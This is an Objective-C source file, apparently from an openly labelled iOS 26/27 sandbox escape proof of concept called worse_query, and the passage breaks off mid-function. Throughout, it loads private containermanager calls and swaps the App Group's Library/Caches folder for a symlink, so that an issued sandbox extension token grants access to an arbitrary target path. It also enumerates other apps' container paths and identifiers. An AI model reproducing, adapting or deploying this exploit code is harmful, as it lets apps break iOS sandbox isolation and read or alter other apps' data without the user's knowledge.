//  worse_query.m
//  worse_query
//
//  Created by Taj C on 8/20/26.
//
//  The sandbox escape, ported from WQ Files (WQAccess.m, WQAccessSafety.h,
//  GPL-3.0-or-later), exactly: the same App Group resolution, the same
//  container path order, the same Caches swap (preserve + symlink), the same
//  grant flow (verify the token opens the target, else the other query flags)
//  and the same cleanup. Public API kept as worse_query_app_group(),
//  worse_query(target, alt_flags, create_dir) and worse_query_release(handle);
//  WQ Files keeps its own wq_grant/wq_log/wq_query on top.
//
/*
     worse_query - A sandbox escape PoC for iOS 26 and 27, again.
     Copyright (C) 2026 Taj C (forcequit)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     If not, see <https://www.gnu.org/licenses/>.
 */

#import <Foundation/Foundation.h>
#include <dispatch/dispatch.h>
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <objc/message.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/attr.h>
#include <sys/file.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <xpc/xpc.h>
#include "worse_query.h"

// ----------------------------------------------------------------------------
// Logging: a bounded buffer plus stdout, the way WQ Files does it.
// ----------------------------------------------------------------------------

static NSMutableString *gLog;
static NSLock *gLogLock;
static BOOL gQuiet = NO;

// Silence the C log (NSLog + stdout) while resolving many container labels:
// the per-container grant otherwise floods the pipe and the UI with thousands
// of lines. Swift-side diagnostics still print.
void worse_query_set_quiet(int quiet)
{
    gQuiet = quiet != 0;
}

static void wq_log(NSString *format, ...)
{
    if (gQuiet) return;
    int savedErrno = errno;   // NSLog and the string work can overwrite errno
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gLog = [NSMutableString new]; gLogLock = [NSLock new]; });
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    NSLog(@"[worse_query] %@", line);
    printf("[worse_query] %s\n", line.UTF8String ?: "");
    [gLogLock lock];
    [gLog appendFormat:@"%@\n", line];
    if (gLog.length > 1024 * 1024 + 1024 * 1024 / 4) {
        NSRange cut = [gLog rangeOfString:@"\n" options:0 range:NSMakeRange(gLog.length - 1024 * 1024, 1024 * 1024)];
        NSUInteger end = cut.location == NSNotFound ? gLog.length - 1024 * 1024 : NSMaxRange(cut);
        [gLog deleteCharactersInRange:NSMakeRange(0, end)];
    }
    [gLogLock unlock];
    errno = savedErrno;
}

static NSString *wq_errno(int err) { return [NSString stringWithFormat:@"%s (errno %d)", strerror(err), err]; }

// ----------------------------------------------------------------------------
// Portable helpers from WQAccessSafety.h
// ----------------------------------------------------------------------------

static BOOL WQSameObject(const struct stat *a, const struct stat *b)
{
    return a->st_dev == b->st_dev && a->st_ino == b->st_ino;
}

// Only Apple's documented /var alias is allowed. Do not standardize away '..'
// before walking: every actual ancestor must be opened without following links.
static NSString *WQCanonicalVarPath(NSString *path)
{
    if ([path isEqualToString:@"/var"] || [path hasPrefix:@"/var/"])
        return [@"/private" stringByAppendingString:path];
    return path;
}

static int WQOpenDirectoryNoLinksFlags(NSString *path, int flags)
{
    path = WQCanonicalVarPath(path);
    if (![path hasPrefix:@"/"] || [path rangeOfString:@"\0"].location != NSNotFound) { errno = EINVAL; return -1; }
    // Ancestors need traversal, not enumeration. A file/folder-specific sandbox
    // extension need not grant read-directory rights on all container parents.
    int fd = open("/", O_SEARCH | O_CLOEXEC);
    if (fd < 0) return -1;
    for (NSString *part in [path componentsSeparatedByString:@"/"]) {
        if (!part.length) continue;
        if ([part isEqualToString:@"."] || [part isEqualToString:@".."]) { close(fd); errno = EINVAL; return -1; }
        int next = openat(fd, part.fileSystemRepresentation, O_SEARCH | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
        int err = errno;
        close(fd);
        if (next < 0) { errno = err; return -1; }
        fd = next;
    }
    if (flags == O_SEARCH) return fd;
    int result = openat(fd, ".", flags | O_DIRECTORY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
    int err = errno;
    close(fd);
    if (result < 0) errno = err;
    return result;
}

static int WQOpenDirectoryNoLinks(NSString *path)
{
    return WQOpenDirectoryNoLinksFlags(path, O_RDONLY);
}

static int WQOpenRegularAt(int parent, const char *name, int flags, mode_t mode)
{
    // Never allow truncation before the file type has been verified.
    if (flags & O_TRUNC) { errno = EINVAL; return -1; }
    struct stat entry;
    if (fstatat(parent, name, &entry, AT_SYMLINK_NOFOLLOW) == 0) {
        if (!S_ISREG(entry.st_mode)) { errno = EINVAL; return -1; }
    } else if (errno != ENOENT || !(flags & O_CREAT)) return -1;
    int fd = openat(parent, name, flags | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC, mode);
    if (fd < 0) return -1;
    struct stat st = {0};
    if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode)) {
        int err = errno;
        if (!S_ISREG(st.st_mode)) err = EINVAL;
        close(fd); errno = err; return -1;
    }
    return fd;
}

static BOOL WQWriteBytes(int fd, NSData *data)
{
    const uint8_t *bytes = data.bytes;
    size_t done = 0;
    while (done < data.length) {
        ssize_t n = write(fd, bytes + done, data.length - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { if (n == 0) errno = EIO; return NO; }
        done += (size_t)n;
    }
    return fsync(fd) == 0;
}

// A durable intent file precedes the rename. The preserved directory itself is
// never removed. Recovery accepts only our exact symlink or the original inode.
static const char *const WQCacheMarker = ".wq-caches-swap.plist";
static const char *const WQCacheMarkerTemp = ".wq-caches-swap.plist.tmp";
static const char *const WQCacheSaved = ".wq-caches-preserved";
static const char *const WQCacheLock = ".wq-caches-lock";

static BOOL WQCacheInvalidMarkerCanBeDiscarded(int library)
{
    struct stat saved, caches;
    if (fstatat(library, WQCacheSaved, &saved, AT_SYMLINK_NOFOLLOW) == 0) { errno = EEXIST; return NO; }
    if (errno != ENOENT) return NO;
    if (fstatat(library, "Caches", &caches, AT_SYMLINK_NOFOLLOW) != 0) return NO;
    if (!S_ISDIR(caches.st_mode)) { errno = EINVAL; return NO; }
    if (unlinkat(library, WQCacheMarker, 0) != 0) return NO;
    return fsync(library) == 0;
}

static BOOL WQCacheSwapRecover(int library)
{
    int marker = WQOpenRegularAt(library, WQCacheMarker, O_RDONLY, 0);
    if (marker < 0) {
        if (errno != ENOENT) return NO;
        struct stat saved;
        if (fstatat(library, WQCacheSaved, &saved, AT_SYMLINK_NOFOLLOW) == 0) { errno = EEXIST; return NO; }
        return errno == ENOENT;
    }
    struct stat ms;
    if (fstat(marker, &ms) != 0 || ms.st_size <= 0 || ms.st_size > 65536) {
        close(marker);
        errno = EINVAL;
        return WQCacheInvalidMarkerCanBeDiscarded(library);
    }
    NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)ms.st_size];
    size_t done = 0;
    while (done < data.length) {
        ssize_t n = read(marker, (uint8_t *)data.mutableBytes + done, data.length - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) {
            close(marker);
            errno = EIO;
            return WQCacheInvalidMarkerCanBeDiscarded(library);
        }
        done += (size_t)n;
    }
    close(marker);
    id record = [NSPropertyListSerialization propertyListWithData:data options:0 format:NULL error:nil];
    if (![record isKindOfClass:NSDictionary.class] || ![record[@"Format"] isEqual:@1] ||
        ![record[@"Device"] isKindOfClass:NSNumber.class] || ![record[@"Inode"] isKindOfClass:NSNumber.class] ||
        ![record[@"Target"] isKindOfClass:NSString.class]) {
        errno = EINVAL;
        return WQCacheInvalidMarkerCanBeDiscarded(library);
    }
    struct stat original = {0}, current = {0};
    original.st_dev = [record[@"Device"] intValue];
    original.st_ino = [record[@"Inode"] unsignedLongLongValue];
    BOOL savedExists = fstatat(library, WQCacheSaved, &original, AT_SYMLINK_NOFOLLOW) == 0;
    if (!savedExists && errno != ENOENT) return NO;
    struct stat expected = {0};
    expected.st_dev = [record[@"Device"] intValue];
    expected.st_ino = [record[@"Inode"] unsignedLongLongValue];
    if (savedExists && (!S_ISDIR(original.st_mode) || !WQSameObject(&original, &expected))) { errno = EINVAL; return NO; }
    BOOL cachesExists = fstatat(library, "Caches", &current, AT_SYMLINK_NOFOLLOW) == 0;
    if (!cachesExists && errno != ENOENT) return NO;
    if (savedExists) {
        if (cachesExists) {
            char link[65536];
            ssize_t n = S_ISLNK(current.st_mode) ? readlinkat(library, "Caches", link, sizeof(link) - 1) : -1;
            if (n < 0) { errno = EEXIST; return NO; }
            link[n] = 0;
            // The link was created from the target's file-system form, which
            // decomposes characters (é, ü, Hangul): compare in that form, or a
            // precomposed target never matches and the swap stays stuck.
            NSString *recorded = record[@"Target"];
            BOOL ours = [recorded isEqualToString:[NSString stringWithUTF8String:link] ?: @""] ||
                (recorded.length && strcmp(link, recorded.fileSystemRepresentation) == 0);
            if (!ours) { errno = EEXIST; return NO; }
            if (unlinkat(library, "Caches", 0) != 0) return NO;
        }
        if (renameatx_np(library, WQCacheSaved, library, "Caches", RENAME_EXCL) != 0) return NO;
    } else if (!cachesExists || !S_ISDIR(current.st_mode) || !WQSameObject(&current, &expected)) {
        errno = EINVAL; return NO;
    }
    return unlinkat(library, WQCacheMarker, 0) == 0;
}

// Manual repair (the startup check's Reset Access Cache): puts Library/Caches
// back to a plain folder whatever state it is in, e.g. a symbolic link left
// by another worse_query app sharing the App Group (issue #42). Nothing is
// deleted: anything in the way is renamed to .wq-caches-reset-<id>. `done`
// gets a short description of the steps, for the Log.
static BOOL WQCacheSwapReset(int library, NSMutableArray<NSString *> *done)
{
    if (unlinkat(library, WQCacheMarkerTemp, 0) == 0) [done addObject:@"removed the temporary marker"];
    NSString *(^aside)(void) = ^NSString *{ return [@".wq-caches-reset-" stringByAppendingString:NSUUID.UUID.UUIDString]; };
    struct stat st;
    if (fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) == 0) {
        if (S_ISLNK(st.st_mode)) {
            if (unlinkat(library, "Caches", 0) != 0) return NO;
            [done addObject:@"removed the Caches link"];
        } else if (!S_ISDIR(st.st_mode)) {
            NSString *name = aside();
            if (renameatx_np(library, "Caches", library, name.fileSystemRepresentation, RENAME_EXCL) != 0) return NO;
            [done addObject:[@"moved a non-folder Caches to " stringByAppendingString:name]];
        }
    } else if (errno != ENOENT) return NO;
    if (fstatat(library, WQCacheSaved, &st, AT_SYMLINK_NOFOLLOW) == 0) {
        BOOL cachesFree = fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0 && errno == ENOENT;
        if (cachesFree) {
            if (renameatx_np(library, WQCacheSaved, library, "Caches", RENAME_EXCL) != 0) return NO;
            [done addObject:@"restored the preserved Caches"];
        } else {
            NSString *name = aside();
            if (renameatx_np(library, WQCacheSaved, library, name.fileSystemRepresentation, RENAME_EXCL) != 0) return NO;
            [done addObject:[@"moved the preserved Caches to " stringByAppendingString:name]];
        }
    } else if (errno != ENOENT) return NO;
    if (unlinkat(library, WQCacheMarker, 0) == 0) [done addObject:@"removed the swap marker"];
    else if (errno != ENOENT) return NO;
    if (fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) {
        if (errno != ENOENT || mkdirat(library, "Caches", 0755) != 0) return NO;
        [done addObject:@"created Caches"];
    } else if (!S_ISDIR(st.st_mode)) { errno = EINVAL; return NO; }
    return fsync(library) == 0;
}

// Explicit repair only (Reset Access Cache). Token requests keep refusing a
// .wq-caches-lock that is not a regular file. Repair moves such an entry (a
// link, folder, pipe...) aside with a no-replace rename to
// .wq-caches-lock-quarantine-<id>; its target and contents are never
// followed, opened or removed. Then a new regular lock is created exclusively.
// Returns the open lock descriptor, or -1 with errno set.
static int WQCacheLockOpenForRepair(int library, NSMutableArray<NSString *> *done)
{
    int lock = WQOpenRegularAt(library, WQCacheLock, O_RDWR | O_CREAT, 0600);
    if (lock >= 0) return lock;
    struct stat st;
    if (fstatat(library, WQCacheLock, &st, AT_SYMLINK_NOFOLLOW) != 0) return -1;
    if (S_ISREG(st.st_mode)) { errno = EBUSY; return -1; }   // a regular lock that still could not be opened
    NSString *name = [@".wq-caches-lock-quarantine-" stringByAppendingString:NSUUID.UUID.UUIDString];
    if (renameatx_np(library, WQCacheLock, library, name.fileSystemRepresentation, RENAME_EXCL) != 0) return -1;
    struct stat moved;
    BOOL same = fstatat(library, name.fileSystemRepresentation, &moved, AT_SYMLINK_NOFOLLOW) == 0 && WQSameObject(&moved, &st);
    NSString *kind = S_ISLNK(st.st_mode) ? @"link" : S_ISDIR(st.st_mode) ? @"folder" : @"special file";
    [done addObject:[NSString stringWithFormat:@"moved a non-regular lock (%@%@) to %@", kind,
                     same ? @"" : @", replaced meanwhile", name]];
    lock = WQOpenRegularAt(library, WQCacheLock, O_RDWR | O_CREAT | O_EXCL, 0600);
    if (lock < 0) return -1;
    if (fsync(library) != 0) { int err = errno; close(lock); errno = err; return -1; }
    [done addObject:@"created a new lock"];
    return lock;
}

static BOOL WQCacheSwapBegin(int library, NSString *target)
{
    if (!WQCacheSwapRecover(library)) return NO;
    struct stat st;
    if (fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) {
        if (errno != ENOENT || mkdirat(library, "Caches", 0755) != 0 ||
            fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) return NO;
    }
    if (!S_ISDIR(st.st_mode)) { errno = EINVAL; return NO; }
    NSDictionary *record = @{ @"Format": @1, @"Device": @(st.st_dev), @"Inode": @(st.st_ino), @"Target": target };
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:record format:NSPropertyListBinaryFormat_v1_0 options:0 error:nil];
    if (!data) { errno = EINVAL; return NO; }
    // A failed marker write must never leave a partial marker behind: write a
    // temporary sibling, flush it, then atomically rename it into place.
    unlinkat(library, WQCacheMarkerTemp, 0);
    int marker = WQOpenRegularAt(library, WQCacheMarkerTemp, O_WRONLY | O_CREAT | O_EXCL, 0600);
    if (marker < 0) return NO;
    BOOL durable = WQWriteBytes(marker, data);   // flushes the marker's contents
    if (close(marker) != 0) durable = NO;
    if (!durable) {
        unlinkat(library, WQCacheMarkerTemp, 0);
        return NO;
    }
    if (renameatx_np(library, WQCacheMarkerTemp, library, WQCacheMarker, RENAME_EXCL) != 0) {
        unlinkat(library, WQCacheMarkerTemp, 0);
        return NO;
    }
    if (renameatx_np(library, "Caches", library, WQCacheSaved, RENAME_EXCL) != 0) return NO;
    return symlinkat(target.fileSystemRepresentation, library, "Caches") == 0;
}

// The group container root from the path an App Group token covers:
// "/private/var/mobile/Containers/Shared/AppGroup/<one name>/Library/Caches"
// gives ".../AppGroup/<one name>"; anything else gives nil.
static NSString *WQGroupRootFromTokenPath(NSString *path)
{
    if (!path.length) return nil;
    NSString *p = WQCanonicalVarPath(path);
    if (![p hasSuffix:@"/Library/Caches"]) return nil;
    NSString *root = [p substringToIndex:p.length - @"/Library/Caches".length];
    if (![root.stringByDeletingLastPathComponent isEqualToString:@"/private/var/mobile/Containers/Shared/AppGroup"]) return nil;
    NSString *name = root.lastPathComponent;
    if (!name.length || [name isEqualToString:@"."] || [name isEqualToString:@".."]) return nil;
    return root;
}

// The App Group folder the container manager hands out tokens for. Inside
// LiveContainer, NSFileManager returns a stand-in under LiveContainer's own
// group (<real group>/LiveContainer/Data/AppGroup/<id>); the token is for the
// real group's Library/Caches, so swapping the stand-in never works (#65).
static NSString *WQGroupRootForPath(NSString *path)
{
    if (!path.length) return nil;
    NSRange lc = [path rangeOfString:@"/LiveContainer/Data/AppGroup/"];
    if (lc.location == NSNotFound) return path;
    NSString *real = [path substringToIndex:lc.location];
    // Only a container directly under Shared/AppGroup qualifies.
    NSString *parent = WQCanonicalVarPath(real.stringByDeletingLastPathComponent);
    if (![parent isEqualToString:@"/private/var/mobile/Containers/Shared/AppGroup"]) return path;
    return real;
}

// ----------------------------------------------------------------------------
// worse_query types (containermanager)
// ----------------------------------------------------------------------------

typedef void *(*cq_create_fn)(void);
typedef void (*cq_set_u64_fn)(void *, uint64_t);
typedef void (*cq_set_ids_fn)(void *, xpc_object_t);
typedef void *(*cq_result_fn)(void *);
typedef void (*cq_free_fn)(void *);
typedef char *(*cq_token_fn)(void *);
typedef int64_t (*ext_consume_fn)(const char *);
typedef int (*ext_release_fn)(int64_t);
// The callback returns true to continue; a void block leaves that value undefined.
typedef void (*cq_iterate_fn)(void *, bool (^)(void *));
typedef const char *(*co_get_path_fn)(void *);
typedef const char *(*co_get_id_fn)(void *);

// ----------------------------------------------------------------------------
// App Group, resolved from the entitlements of the running binary (WQAccess.m)
// ----------------------------------------------------------------------------

typedef struct __SecTask *SecTaskRef;
extern SecTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(SecTaskRef task, CFStringRef entitlement, CFErrorRef *error);

static int64_t wq_query_token_ex(NSString *group, BOOL altFlags, BOOL consumeIt, NSString **covered);

static BOOL wq_is_dir(NSString *path)
{
    struct stat st;
    return path.length && lstat(path.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode);
}

// The App Group folder a token is issued for, read from an unused token
// (its last field is ".../AppGroup/<UUID>/Library/Caches"). Under
// LiveContainer this is the only reliable answer: the container manager
// gives no path and LiveContainer's stand-in can be anywhere (#65).
static NSString *wq_token_group_root(NSString *group)
{
    for (int alt = 0; alt < 2; alt++) {
        NSString *covered = nil;
        (void)wq_query_token_ex(group, alt == 1, NO, &covered);
        NSString *root = WQGroupRootFromTokenPath(covered);
        if (root) return root;
    }
    return nil;
}

// The group container's path as the container manager knows it: the one
// worse_query's token is issued for. nil when it can't be asked.
static NSString *wq_cm_group_path(NSString *group)
{
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return nil;
    void *(*create)(void) = (void *(*)(void))dlsym(mgr, "container_query_create");
    void (*setClass)(void *, uint64_t) = (void (*)(void *, uint64_t))dlsym(mgr, "container_query_set_class");
    void (*setGroups)(void *, xpc_object_t) = (void (*)(void *, xpc_object_t))dlsym(mgr, "container_query_set_group_identifiers");
    void (*iterate)(void *, bool (^)(void *)) = (void (*)(void *, bool (^)(void *)))dlsym(mgr, "container_query_iterate_results_sync");
    void (*freeQuery)(void *) = (void (*)(void *))dlsym(mgr, "container_query_free");
    const char *(*getPath)(void *) = (const char *(*)(void *))dlsym(mgr, "container_object_get_path");
    __block NSString *found = nil;
    if (create && setClass && setGroups && iterate && freeQuery && getPath) {
        void *query = create();
        if (query) {
            setClass(query, 7);   // app group container
            setGroups(query, xpc_string_create(group.UTF8String));
            iterate(query, ^bool(void *object) {
                const char *path = object ? getPath(object) : NULL;
                if (path && path[0]) { found = @(path); return false; }
                return true;
            });
            freeQuery(query);
        }
    }
    dlclose(mgr);
    return found.length ? found : nil;
}

static NSString *wq_group_root(NSString *group)
{
    if (!group) return nil;
    static NSMutableDictionary<NSString *, NSString *> *roots;
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    [lock lock];
    if (roots[group]) { NSString *root = roots[group]; [lock unlock]; return root; }
    [lock unlock];
    NSString *path = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group].path;
    NSString *root = nil;
    // 1. The folder access tokens are really issued for decides (#65).
    //    Under LiveContainer, NSFileManager's answer is a stand-in for every
    //    group except the one LiveContainer itself uses.
    NSString *tokenRoot = wq_token_group_root(group);
    if (tokenRoot && wq_is_dir(tokenRoot)) {
        root = tokenRoot;
        if (!path.length) wq_log(@"App group %@: NSFileManager gives no folder; access tokens are issued for %@", group, tokenRoot);
        else if (![tokenRoot isEqualToString:WQCanonicalVarPath(path)])
            wq_log(@"App group %@: access tokens are issued for %@; using it instead of %@", group, tokenRoot, path);
        else wq_log(@"App group %@: access tokens are issued for its folder", group);
    } else if (tokenRoot) {
        wq_log(@"App group %@: tokens are issued for %@, but it can't be reached (%@)", group, tokenRoot, wq_errno(errno));
    } else {
        wq_log(@"App group %@: an access token didn't say which folder it is for", group);
    }
    // 2. Without a usable token answer: the container manager's path.
    if (!root) {
        NSString *managed = WQCanonicalVarPath(wq_cm_group_path(group) ?: @"");
        if (wq_is_dir(managed)) {
            root = managed;
            wq_log(@"App group %@: using the container manager's folder %@", group, managed);
        }
    }
    // 3. Last resort: NSFileManager's answer, mapped out of a LiveContainer
    //    stand-in when it has that shape.
    if (!root) {
        root = WQGroupRootForPath(path);
        if (root && ![root isEqualToString:path]) {
            if (wq_is_dir(root)) wq_log(@"App group %@: LiveContainer stand-in %@; using the group folder %@", group, path, root);
            else root = path;
        }
    }
    if (!root) return nil;
    [lock lock];
    if (!roots) roots = [NSMutableDictionary new];
    roots[group] = root;
    [lock unlock];
    return root;
}

// All App Group identifiers of the running binary, in entitlement order.
// Non-ARC build: SecTaskCopyValueForEntitlement returns +1; we take ownership
// for the static cache and never CFRelease it (unlike WQFiles which uses ARC
// and __bridge_transfer).
static NSArray<NSString *> *wq_entitled_groups_from_task(void)
{
    static NSArray<NSString *> *groups;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        SecTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
        if (task) {
            CFTypeRef value = SecTaskCopyValueForEntitlement(task, CFSTR("com.apple.security.application-groups"), NULL);
            if (value) {
                if (CFGetTypeID(value) == CFArrayGetTypeID()) {
                    groups = (__bridge NSArray *)value;  // take ownership, do NOT CFRelease
                } else {
                    CFRelease(value);
                }
            }
            CFRelease(task);
        }
    });
    return groups;
}

// Fallback: read App Group entitlements from embedded.mobileprovision.
// Autoreleased result from propertyListWithData must be retained for static storage.
static NSArray<NSString *> *wq_entitled_groups_from_provisioning(void)
{
    NSString *profilePath = [[NSBundle mainBundle] pathForResource:@"embedded" ofType:@"mobileprovision"];
    if (!profilePath || ![[NSFileManager defaultManager] fileExistsAtPath:profilePath]) return nil;
    FILE *pipe = popen([@"/usr/bin/security cms -D -i " stringByAppendingString:profilePath].fileSystemRepresentation, "r");
    if (!pipe) return nil;
    char buf[4096];
    NSMutableData *outData = [NSMutableData data];
    size_t n;
    while ((n = fread(buf, 1, sizeof(buf), pipe)) > 0) {
        [outData appendBytes:buf length:n];
    }
    pclose(pipe);
    if (!outData.length) return nil;
    NSData *xmlData = outData;
    NSPropertyListFormat format;
    NSError *error = nil;
    id plist = [NSPropertyListSerialization propertyListWithData:xmlData options:0 format:&format error:&error];
    if (!plist || ![plist isKindOfClass:NSDictionary.class]) return nil;
    NSDictionary *entitlements = plist[@"Entitlements"];
    if (![entitlements isKindOfClass:NSDictionary.class]) return nil;
    NSArray *groups = entitlements[@"com.apple.security.application-groups"];
    if (![groups isKindOfClass:NSArray.class]) return nil;
    return groups;
}

static NSArray<NSString *> *wq_entitled_groups(void)
{
    NSArray<NSString *> *groups = wq_entitled_groups_from_task();
    if (groups && groups.count > 0) return groups;
    return wq_entitled_groups_from_provisioning();
}

const char *worse_query_app_group(void)
{
    // Prefer a group whose NSFileManager folder is the one tokens are
    // issued for: under LiveContainer that is the group LiveContainer
    // itself uses (it prefers SideStore's, while the entitlement list may
    // start with AltStore's), elsewhere simply the first group (#65).
    NSArray<NSString *> *groups = wq_entitled_groups();
    NSMutableArray<NSString *> *ordered = [NSMutableArray new];
    for (id candidate in groups) {
        if (![candidate isKindOfClass:NSString.class]) continue;
        NSString *fm = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:candidate].path;
        NSString *token = wq_token_group_root(candidate);
        BOOL agrees = fm.length && token && [token isEqualToString:WQCanonicalVarPath(fm)];
        if (agrees) [ordered insertObject:candidate atIndex:0]; else [ordered addObject:candidate];
        if (agrees) break;
    }
    for (id candidate in groups)
        if ([candidate isKindOfClass:NSString.class] && ![ordered containsObject:candidate]) [ordered addObject:candidate];
    for (NSString *candidate in ordered) {
        NSString *root = wq_group_root(candidate);
        if (root) {
            wq_log(@"App group: %@ (entitled: %@)", candidate,
                   groups.count ? [groups componentsJoinedByString:@", "] : @"none");
            return candidate.UTF8String ? strdup(candidate.UTF8String) : NULL;
        }
    }
    wq_log(@"App group: NONE (entitled: %@)", groups.count ? [groups componentsJoinedByString:@", "] : @"none");
    return NULL;
}

// ----------------------------------------------------------------------------
// Container label: container-manager identifier for a container folder, the
// way WQ Files resolves it. The metadata plist is normally root-only (0600),
// so reading it as `mobile` fails — which is why folders only ever showed
// their UUID. The identifier xattr and a containermanager enumeration do not
// need that file. Paths in the enumeration may use /var or /private/var, so
// both forms are indexed.
// ----------------------------------------------------------------------------

static NSDictionary<NSString *, NSString *> *wq_container_id_map(void)
{
    static NSDictionary<NSString *, NSString *> *cached;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSMutableDictionary<NSString *, NSString *> *map = [NSMutableDictionary dictionary];
        void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (mgr) {
            void *(*create)(void) = (void *(*)(void))dlsym(mgr, "container_query_create");
            void (*setClass)(void *, uint64_t) = (void (*)(void *, uint64_t))dlsym(mgr, "container_query_set_class");
            void (*iterate)(void *, bool (^)(void *)) = (void (*)(void *, bool (^)(void *)))dlsym(mgr, "container_query_iterate_results_sync");
            void (*freeQuery)(void *) = (void (*)(void *))dlsym(mgr, "container_query_free");
            const char *(*getPath)(void *) = (const char *(*)(void *))dlsym(mgr, "container_object_get_path");
            const char *(*getId)(void *) = (const char *(*)(void *))dlsym(mgr, "container_object_get_identifier");
            if (!getId) getId = (const char *(*)(void *))dlsym(mgr, "container_result_get_identifier");
            if (create && setClass && iterate && freeQuery && getPath && getId) {
                const uint64_t classes[] = { 0, 2, 5, 7, 8, 10, 11, 13 };
                for (size_t i = 0; i < sizeof(classes) / sizeof(classes[0]); i++) {
                    void *query = create();
                    if (!query) continue;
                    setClass(query, classes[i]);
                    iterate(query, ^bool(void *object) {
                        if (!object) return true;
                        const char *path = getPath(object);
                        const char *ident = getId(object);
                        if (path && path[0] && ident && ident[0]) {
                            NSString *p = [NSString stringWithUTF8String:path];
                            if (p.length && !map[p]) map[p] = [NSString stringWithUTF8String:ident];
                        }
                        return true;
                    });
                    freeQuery(query);
                }
            }
            dlclose(mgr);
        }
        cached = [map copy];
    });
    return cached;
}

// Parse the iOS 27.2+ container "identity" xattr: UTF-8 text with lines like
// "v: 01", "schema: 002", "uuid: …", "identifier: group.com.apple.newsd".
// Returns the single identifier line's value, or nil if none/several/blank.
static NSString *wq_identity_identifier(NSData *value)
{
    if (value.length == 0 || value.length > 4096) return nil;
    NSString *text = [[NSString alloc] initWithData:value encoding:NSUTF8StringEncoding];
    if (!text.length) return nil;
    NSString *found = nil;
    for (NSString *rawLine in [text componentsSeparatedByString:@"\n"]) {
        NSString *line = [rawLine stringByTrimmingCharactersInSet:NSCharacterSet.newlineCharacterSet];
        if (![line hasPrefix:@"identifier:"]) continue;
        NSString *val = [[line substringFromIndex:@"identifier:".length]
                         stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceCharacterSet];
        if (!val.length || [val containsString:@" "]) continue;
        if (found && ![found isEqualToString:val]) return nil;   // several disagree
        found = val;
    }
    return found;
}

const char *worse_query_label_for_path(const char *path)
{
    if (!path || !*path) return NULL;
    // 1. Identifier xattr on the container folder: no file read needed, but
    //    on a foreign container it can require a live token (caller's job).
    char buf[512];
    ssize_t len = getxattr(path, "com.apple.containermanager.identifier", buf, sizeof(buf) - 1, 0, 0);
    if (len > 0) { buf[len] = 0; return strdup(buf); }

    // 1b. iOS 27.2+: the identity attribute carries "identifier: <id>" text.
    char ibuf[4096];
    ssize_t ilen = getxattr(path, "com.apple.containermanager.identity", ibuf, sizeof(ibuf), 0, 0);
    if (ilen > 0) {
        NSString *fromIdentity = wq_identity_identifier([NSData dataWithBytes:ibuf length:(NSUInteger)ilen]);
        if (fromIdentity.length) return strdup(fromIdentity.UTF8String);
    }

    // 2. Container-manager enumeration: path -> identifier, no file permission.
    NSDictionary<NSString *, NSString *> *map = wq_container_id_map();
    if (map.count) {
        NSString *key = [NSString stringWithUTF8String:path];
        NSString *hit = map[key];
        if (!hit) {
            // /private/var/... <-> /var/... : containers may be listed under either.
            NSString *alt = nil;
            if ([key hasPrefix:@"/private/var/"]) alt = [key substringFromIndex:8];   // drop "/private"
            else if ([key hasPrefix:@"/var/"]) alt = [@"/private" stringByAppendingString:key];
            if (alt) hit = map[alt];
        }
        if (hit.length) return strdup(hit.UTF8String);
    }
    return NULL;
}

// Diagnostics: how many path->identifier pairs the containermanager enumeration
// returned. 0 means the enumeration is denied on this device/entitlement.
uint64_t worse_query_container_map_count(void)
{
    return (uint64_t)wq_container_id_map().count;
}

// ----------------------------------------------------------------------------
// worse_query
// ----------------------------------------------------------------------------

static void wq_release_handle(int64_t handle)
{
    static ext_release_fn release;
    if (!release) release = (ext_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release && handle >= 0) release(handle);
}

static int64_t wq_query_token(NSString *group, BOOL altFlags)
{
    return wq_query_token_ex(group, altFlags, YES, NULL);
}

// `consumeIt` NO: only ask, for *covered (the path the token is issued for,
// its last field) without using the token.
static int64_t wq_query_token_ex(NSString *group, BOOL altFlags, BOOL consumeIt, NSString **covered)
{
    if (covered) *covered = nil;
    static void *mgr;
    static cq_create_fn create;
    static cq_set_u64_fn setClass, setFlags, setPart;
    static cq_set_ids_fn setGroups;
    static cq_result_fn single;
    static cq_free_fn freeQuery;
    static cq_token_fn copyToken;
    static ext_consume_fn consume;
    static co_get_path_fn resultPath;
    if (!mgr) {
